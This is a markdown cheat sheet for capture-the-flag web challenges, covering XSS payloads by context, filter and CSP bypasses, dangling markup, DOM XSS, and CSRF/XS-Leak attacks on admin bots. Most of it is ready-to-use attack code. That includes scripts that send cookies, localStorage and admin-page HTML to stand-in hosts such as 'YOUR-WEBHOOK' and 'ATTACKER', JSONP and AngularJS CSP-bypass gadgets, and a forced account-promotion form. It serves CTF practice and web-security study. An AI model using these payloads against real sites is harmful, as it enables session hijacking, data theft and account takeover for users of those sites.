---
title: XSS, CSP bypass and admin-bot challenges
category: web
tags: [xss, cross-site scripting, reflected, stored, dom xss, csp, content-security-policy, nonce, strict-dynamic, jsonp, angularjs, base-uri, dangling markup, admin bot, puppeteer, report to admin, cookie stealing, httponly, dompurify, mutation xss, webhook, exfiltration, csrf]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection, https://portswigger.net/web-security/cross-site-scripting/cheat-sheet, https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html, https://csp-evaluator.withgoogle.com/, https://github.com/zigoo0/JSONBee, https://portswigger.net/research/bypassing-csp-with-dangling-iframes]
---
# XSS, CSP bypass and admin-bot challenges

## Recognizing an admin-bot XSS challenge
**When you see:** "Report URL to admin", "The admin will check your post", a `bot.js`/`admin.py` using Puppeteer/Playwright/Selenium, flag stored in the bot's cookie, localStorage, or on a page only the admin can view (`/admin/flag`).
**Try:** Read the bot source: which domain it sets the cookie on, whether `httpOnly` is set, what URL patterns it accepts, how long it waits. Then pick the exfil path.
```js
// typical bot: await page.setCookie({name:'flag', value:FLAG, domain:'localhost', httpOnly:false}); await page.goto(url)
// exfil cookie (if not httpOnly)
<script>fetch('https://YOUR-WEBHOOK/?c='+encodeURIComponent(document.cookie))</script>
<img src=x onerror="location='https://YOUR-WEBHOOK/?c='+btoa(document.cookie)">
// httpOnly cookie: read the admin-only page instead and send its HTML
<script>fetch('/admin/flag').then(r=>r.text()).then(t=>fetch('https://YOUR-WEBHOOK/',{method:'POST',body:t,mode:'no-cors'}))</script>
```
**Pitfalls:** The bot often visits `http://localhost:PORT` or an internal hostname, not the public URL - your XSS must be on the origin that holds the cookie. Use a request bin you control (webhook.site, a requestbin, your own VPS, or ngrok) only as allowed by the CTF rules. Bot timeouts are short: avoid slow chains.
**Sources:** https://portswigger.net/web-security/cross-site-scripting/exploiting

## Basic XSS payloads by context
**When you see:** Input reflected in HTML body, inside an attribute, inside a `<script>` string, in a URL (`href`), or in a template rendered by JS (`innerHTML`).
**Try:**
```html
<!-- HTML body -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<body onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<!-- attribute: break out -->
"><script>alert(1)</script>
" autofocus onfocus=alert(1) x="
' onmouseover=alert(1) '
<!-- inside JS string -->
';alert(1);//         \';alert(1);//        </script><script>alert(1)</script>
${alert(1)}           (inside template literal)
<!-- href / src -->
javascript:alert(1)     java%0ascript:alert(1)     data:text/html,<script>alert(1)</script>
<!-- innerHTML sinks: <script> does NOT run; use event handlers -->
<img src=x onerror=alert(1)>
```
**Pitfalls:** `innerHTML` never executes `<script>` tags. jQuery `$(userInput)` and `.html()` do. Markdown renderers: try `[x](javascript:alert(1))` and raw HTML.
**Sources:** https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

## Filter bypasses (keywords, parentheses, quotes, spaces)
**When you see:** `script`, `alert`, `(`, `'`, spaces or `on` handlers removed/blocked.
**Try:**
```html
<ScRiPt>alert(1)</sCrIpT>     <scr<script>ipt>alert(1)</scr</script>ipt>   (single-pass strip)
<img/src=x/onerror=alert(1)>  <svg/onload=alert(1)//     (no spaces)
alert`1`   onerror=alert;throw 1   setTimeout`alert\x281\x29`             (no parentheses)
eval(atob('YWxlcnQoZG9jdW1lbnQuY29va2llKQ=='))   top['al'+'ert'](1)   window['ev'+'al'](...)
String.fromCharCode(97,108,101,114,116)  /x/.source  (no quotes)
<a href="&#106;avascript:alert(1)">x</a>   (HTML entity inside attribute)
<svg><script>&#97;lert(1)</script></svg>   (entities decoded inside SVG script)
<iframe src="javascript:alert(1)">  <object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
Unicode case folding: <ſcript> uppercases to SCRIPT on servers that uppercase before checking
```
**Pitfalls:** Find out whether the filter is server-side (view raw response) or client-side. Tag/attribute fuzzing with the PortSwigger cheat-sheet list and Burp Intruder quickly shows which survive.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/1%20-%20XSS%20Filter%20Bypass.md

## Reading and evaluating a Content-Security-Policy
**When you see:** `Content-Security-Policy` header or `<meta http-equiv="Content-Security-Policy">`; console errors `Refused to execute inline script because it violates...`.
**Try:** Paste the policy into Google CSP Evaluator; check for `unsafe-inline`, `unsafe-eval`, wildcards, whitelisted CDNs, missing `base-uri`, missing `object-src`, `data:` in script-src, `'self'` combined with upload or JSONP endpoints.
```bash
curl -sI http://target/ | grep -i content-security-policy
```
**Pitfalls:** CSP via `<meta>` cannot use `frame-ancestors`, `report-uri`, or `sandbox`. A CSP header only on some routes (e.g. not on 404 page or static files) gives an unprotected same-origin page to pivot from.
**Sources:** https://csp-evaluator.withgoogle.com/

## CSP bypass: whitelisted CDNs, JSONP and AngularJS gadgets
**When you see:** `script-src 'self' https://cdnjs.cloudflare.com https://www.google.com *.googleapis.com ...`
**Try:**
```html
<!-- JSONP endpoints on an allowed host -->
<script src="https://www.google.com/complete/search?client=chrome&jsonp=alert(1)//"></script>
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>
<script src="https://www.youtube.com/oembed?callback=alert(1);"></script>
<!-- AngularJS from cdnjs + ng-app (CSP-safe, PortSwigger event-based gadget) -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.min.js"></script>
<div ng-app ng-csp><input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'"></div>
<!-- AngularJS + prototype.js gadget ($on.curry returns window) -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/prototype/1.7.2/prototype.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.js"></script>
<div ng-app ng-csp>{{$on.curry.call().alert(document.cookie)}}</div>
```
**Pitfalls:** JSONP callbacks are often restricted to `[A-Za-z0-9_.]` - use `alert`, then chain with dotted names. See JSONBee for a list of JSONP endpoints per domain.
**Sources:** https://github.com/zigoo0/JSONBee, https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html

## CSP bypass: 'self' with uploads, missing base-uri, nonce tricks, object-src
**When you see:** `script-src 'self'` and the site lets you upload files or host content; or `script-src 'nonce-...'` without `base-uri`.
**Try:**
```html
<!-- upload a .js (or any file served with a JS-compatible type) then -->
<script src="/uploads/evil.js"></script>
<!-- polyglot: GIF89a header that is valid JS: GIF89a=1;alert(1) -->
<!-- user-controlled endpoint that reflects text: /api/echo?msg=alert(1)// -->
<script src="/api/echo?msg=alert(document.domain)//"></script>
<!-- missing base-uri: relative script src gets loaded from your host -->
<base href="https://ATTACKER/">
<!-- nonce reuse: if nonce is static or leaked in page, just use it -->
<script nonce="LEAKED">alert(1)</script>
<!-- missing object-src (old browsers) -->
<object data="data:text/html,<script>alert(1)</script>"></object>
<!-- iframe to same-origin page without CSP -->
<iframe src="/404-page-without-csp"></iframe>
```
**Pitfalls:** Modern Chrome blocks script with wrong MIME (`X-Content-Type-Options: nosniff` + `text/plain`). `strict-dynamic` ignores host allowlists but trusts scripts created by trusted scripts - look for a gadget that does `document.createElement('script').src = userValue`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/4%20-%20CSP%20Bypass.md

## Exfiltration when CSP blocks fetch (connect-src) or images
**When you see:** You have JS execution but `connect-src 'self'`/`default-src 'none'` blocks fetch/XHR/img to your host.
**Try:** Top-level navigations are not governed by CSP.
```js
location = 'https://ATTACKER/?c=' + encodeURIComponent(document.cookie)
window.open('https://ATTACKER/?c=' + btoa(document.body.innerHTML))
document.location.href = '//ATTACKER/' + btoa(localStorage.getItem('flag'))
// form submission (form-action not set)
var f=document.createElement('form');f.action='https://ATTACKER/';f.method='POST';var i=document.createElement('input');i.name='d';i.value=document.cookie;f.appendChild(i);document.body.appendChild(f);f.submit()
// DNS prefetch leak (older Chrome): <link rel="dns-prefetch" href="//DATA.ATTACKER">
// WebRTC leak sometimes bypasses CSP
```
**Pitfalls:** Bot may close page right after load; navigate immediately. URL length limits: chunk large data.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html

## Dangling markup (no JS allowed)
**When you see:** HTML injection but strict CSP blocks scripts; secret (CSRF token, flag) appears later on the same page.
**Try:** Open an attribute that swallows the following page content and sends it to you.
```html
<img src='https://ATTACKER/?leak=
<meta http-equiv="refresh" content='0;URL=https://ATTACKER/?leak=
<form action="https://ATTACKER/"><textarea name=x>         (captures following HTML on submit)
<base target='    (window.name dangling via target attribute)
```
**Pitfalls:** Chrome blocks `<img src>` URLs containing both `<` and newline; use `<base target>`/`window.name` trick or `<meta refresh>`.
**Sources:** https://portswigger.net/research/bypassing-csp-with-dangling-iframes

## DOM XSS and client-side sanitizer bypasses (DOMPurify, mXSS)
**When you see:** JS reading `location.hash`, `location.search`, `postMessage`, `document.referrer` into `innerHTML`, `eval`, `setTimeout`, `document.write`, jQuery `$()`; client uses DOMPurify / sanitize-html.
**Try:**
```js
http://target/#<img src=x onerror=alert(1)>
http://target/?q=<svg onload=alert(1)>
// postMessage without origin check, from your page:
w=window.open('http://target/'); setTimeout(()=>w.postMessage('<img src=x onerror=alert(1)>','*'),1000)
// DOM clobbering when code uses window.config || default:
<a id=config href="javascript:alert(1)"></a>   <form id=x><input name=y value=z>
```
**Pitfalls:** Up-to-date DOMPurify is not bypassable without a config mistake (e.g. `ADD_TAGS`, `SAFE_FOR_TEMPLATES` off, sanitizing then mutating with string replace, or using the output in a different context). Check the DOMPurify version for known mXSS (< 2.0.17, < 3.1.3 namespace confusion).
**Sources:** https://portswigger.net/web-security/cross-site-scripting/dom-based

## Stealing data from the admin without XSS (CSRF, XS-Leaks)
**When you see:** Admin bot visits any URL you give it; no XSS on target, but state-changing GET/POST endpoints lack CSRF tokens; cookies `SameSite=None` or bot visits on same site.
**Try:**
```html
<!-- CSRF: make admin promote your account -->
<form action="http://target/admin/promote" method="POST"><input name="user" value="me"></form><script>document.forms[0].submit()</script>
<!-- XS-Leak: search oracle via frame counting / timing / error events -->
<script>for (c of 'abcdef0123456789}') { let s=document.createElement('script'); s.src='http://target/search?q=CTF{'+c; s.onload=()=>fetch('//ATTACKER/?hit='+c); document.body.appendChild(s) }</script>
```
**Pitfalls:** Chrome default `SameSite=Lax` blocks cross-site POST cookies (except top-level GET navigations, and within 2 minutes of cookie set for Lax-by-default). If bot visits `localhost`, your page on another origin is cross-site.
**Sources:** https://xsleaks.dev/, https://portswigger.net/web-security/csrf
